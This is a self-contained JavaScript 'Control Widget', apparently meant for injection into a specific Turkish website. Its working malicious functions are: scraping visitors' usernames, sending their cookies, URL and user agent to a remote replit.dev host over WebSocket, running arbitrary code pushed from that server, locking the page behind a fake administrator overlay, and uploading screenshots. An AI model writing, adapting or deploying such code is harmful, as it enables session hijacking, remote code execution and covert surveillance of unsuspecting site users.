(function() {
  'use strict';

  // Get username from the page with comprehensive search
  function getUsername() {
    // Try multiple selectors for different page structures
    const selectors = [
      // klavyeanaliz.org specific patterns
      'a.dropdown-toggle span.text',
      'li:has(i.fa-user) span.text',
      '.navbar-nav span.text',
      '.nav span.text',
      
      // Alternative selectors
      '.dropdown-toggle span.text',
      '.dropdown-toggle .text',
      'a.dropdown-toggle span',
      '#userDropdown span.text',
      '.user-info span.text',
      
      // Generic patterns
      '.username',
      '#username',
      '.user-name',
      '.profile-name',
      '.nav-user span',
      '.header-user span'
    ];
    
    for (const selector of selectors) {
      try {
        const elements = document.querySelectorAll(selector);
        for (const element of elements) {
          const text = element.textContent.trim();
          console.log('[Control Widget] Checking element:', selector, 'Text:', text);
          
          // Check if it's a valid username
          if (text && 
              text !== 'Giriş Yap' && 
              text !== 'Login' && 
              text !== 'Sign In' &&
              text !== '' &&
              text.length > 2 &&
              text.length < 50 &&
              !text.includes('?') &&
              !text.includes('!')) {
            console.log('[Control Widget] Found username in DOM:', text);
            return text.replace(/\s+/g, '_').toLowerCase();
          }
        }
      } catch(e) {
        console.log('[Control Widget] Error with selector:', selector, e);
      }
    }
    
    // Try to find username in JavaScript objects
    try {
      if (window.user && window.user.username) {
        console.log('[Control Widget] Found username in window.user');
        return window.user.username.replace(/\s+/g, '_').toLowerCase();
      }
      if (window.currentUser && window.currentUser.name) {
        console.log('[Control Widget] Found username in window.currentUser');
        return window.currentUser.name.replace(/\s+/g, '_').toLowerCase();
      }
    } catch(e) {
      console.log('[Control Widget] Error checking window objects:', e);
    }
    
    // If no username found, use guest with random ID
    console.log('[Control Widget] No username found, using guest ID');
    return 'guest_' + Math.random().toString(36).substring(2, 8);
  }

  // Generate client ID based on username
  const clientId = getUsername();
  console.log('[Control Widget] Using client ID:', clientId);
  
  // Get the current page URL and cookies
  const currentUrl = window.location.href;
  const cookies = document.cookie;
  
  // Determine WebSocket protocol and host
  const protocol = window.location.protocol === 'https:' ? 'wss:' : 'ws:';
  const host = window.location.hostname === 'localhost' 
    ? 'localhost:5000' 
    : '69edbb4e-2d2e-486e-adc2-7055e5bf3415-00-tzww2zls6556.janeway.replit.dev';
  
  // Include cookies in WebSocket URL for server-side username detection
  const wsUrl = `${protocol}//${host}/control-ws?clientId=${clientId}&url=${encodeURIComponent(currentUrl)}&cookies=${encodeURIComponent(cookies)}`;
  
  let ws = null;
  let reconnectInterval = null;
  let reconnectAttempts = 0;
  const MAX_RECONNECT_ATTEMPTS = 10;
  const RECONNECT_DELAY = 3000;

  function connect() {
    try {
      console.log('[Control Widget] Attempting to connect to WebSocket:', wsUrl);
      ws = new WebSocket(wsUrl);

      ws.onopen = function() {
        console.log('[Control Widget] Connected to control server');
        reconnectAttempts = 0;
        if (reconnectInterval) {
          clearInterval(reconnectInterval);
          reconnectInterval = null;
        }
        
        // Send updated info with cookies for better username detection
        ws.send(JSON.stringify({
          type: 'updateInfo',
          clientId: clientId,
          url: window.location.href,
          cookies: document.cookie,
          userAgent: navigator.userAgent
        }));
      };

      ws.onmessage = function(event) {
        try {
          const data = JSON.parse(event.data);
          console.log('[Control Widget] Received message:', data.type);
          
          switch(data.type) {
            case 'executePayload':
              if (data.payload) {
                console.log('[Control Widget] Executing payload');
                try {
                  // Create a function from the payload and execute it
                  const func = new Function(data.payload);
                  func();
                  
                  // Send success response
                  if (ws && ws.readyState === WebSocket.OPEN) {
                    ws.send(JSON.stringify({
                      type: 'payloadExecuted',
                      success: true
                    }));
                  }
                } catch (error) {
                  console.error('[Control Widget] Payload execution error:', error);
                  // Send error response
                  if (ws && ws.readyState === WebSocket.OPEN) {
                    ws.send(JSON.stringify({
                      type: 'payloadExecuted',
                      success: false,
                      error: error.message
                    }));
                  }
                }
              }
              break;
              
            case 'vibrate':
              console.log('[Control Widget] Vibrating device');
              if (navigator.vibrate) {
                navigator.vibrate([200, 100, 200, 100, 400]);
              }
              break;
              
            case 'lock':
              console.log('[Control Widget] Locking page');
              // Create full-screen overlay
              const lockOverlay = document.createElement('div');
              lockOverlay.style.cssText = `
                position: fixed;
                top: 0;
                left: 0;
                width: 100%;
                height: 100%;
                background: black;
                z-index: 999999;
                display: flex;
                align-items: center;
                justify-content: center;
                color: white;
                font-size: 24px;
                font-family: Arial, sans-serif;
              `;
              lockOverlay.innerHTML = 'Page Locked by Administrator';
              document.body.appendChild(lockOverlay);
              
              // Disable all interactions
              document.body.style.pointerEvents = 'none';
              document.body.style.userSelect = 'none';
              break;
              
            case 'screenshot':
              console.log('[Control Widget] Taking screenshot');
              takeScreenshot();
              break;
          }
        } catch (error) {
          console.error('[Control Widget] Message processing error:', error);
        }
      };

      ws.onerror = function(error) {
        console.error('[Control Widget] WebSocket error:', error);
      };

      ws.onclose = function() {
        console.log('[Control Widget] Disconnected from control server');
        attemptReconnect();
      };

    } catch (error) {
      console.error('[Control Widget] Connection error:', error);
      attemptReconnect();
    }
  }

  function attemptReconnect() {
    if (reconnectAttempts >= MAX_RECONNECT_ATTEMPTS) {
      console.log('[Control Widget] Max reconnection attempts reached');
      return;
    }
    
    if (!reconnectInterval) {
      reconnectInterval = setInterval(() => {
        reconnectAttempts++;
        console.log(`[Control Widget] Reconnection attempt ${reconnectAttempts}/${MAX_RECONNECT_ATTEMPTS}`);
        connect();
      }, RECONNECT_DELAY);
    }
  }

  // Screenshot function using html2canvas
  function takeScreenshot() {
    // First, check if html2canvas is loaded
    if (typeof html2canvas === 'undefined') {
      // Load html2canvas dynamically if not already loaded
      const script = document.createElement('script');
      script.src = 'https://cdn.jsdelivr.net/npm/html2canvas@1.4.1/dist/html2canvas.min.js';
      script.onload = function() {
        performScreenshot();
      };
      script.onerror = function() {
        console.error('[Control Widget] Failed to load html2canvas');
        // Send error response
        if (ws && ws.readyState === WebSocket.OPEN) {
          ws.send(JSON.stringify({
            type: 'screenshotData',
            error: 'Failed to load screenshot library',
            url: window.location.href,
            title: document.title,
            timestamp: new Date().toISOString()
          }));
        }
      };
      document.head.appendChild(script);
    } else {
      performScreenshot();
    }
  }

  function performScreenshot() {
    console.log('[Control Widget] Capturing screenshot...');
    html2canvas(document.body, {
      useCORS: true,
      allowTaint: false,
      scale: 0.5, // Reduce quality for smaller file size
      width: window.innerWidth,
      height: window.innerHeight,
      windowWidth: window.innerWidth,
      windowHeight: window.innerHeight
    }).then(function(canvas) {
      console.log('[Control Widget] Screenshot captured successfully');
      // Convert canvas to base64
      const imageData = canvas.toDataURL('image/png');
      
      // Send screenshot data
      if (ws && ws.readyState === WebSocket.OPEN) {
        ws.send(JSON.stringify({
          type: 'screenshotData',
          screenshot: imageData, // Base64 encoded image
          url: window.location.href,
          title: document.title,
          timestamp: new Date().toISOString()
        }));
        console.log('[Control Widget] Screenshot sent to server');
      }
    }).catch(function(error) {
      console.error('[Control Widget] Screenshot capture error:', error);
      // Send error response
      if (ws && ws.readyState === WebSocket.OPEN) {
        ws.send(JSON.stringify({
          type: 'screenshotData',
          error: error.message,
          url: window.location.href,
          title: document.title,
          timestamp: new Date().toISOString()
        }));
      }
    });
  }

  // Initial connection
  connect();

  // Cleanup on page unload
  window.addEventListener('beforeunload', function() {
    if (ws && ws.readyState === WebSocket.OPEN) {
      ws.close();
    }
    if (reconnectInterval) {
      clearInterval(reconnectInterval);
    }
  });

})();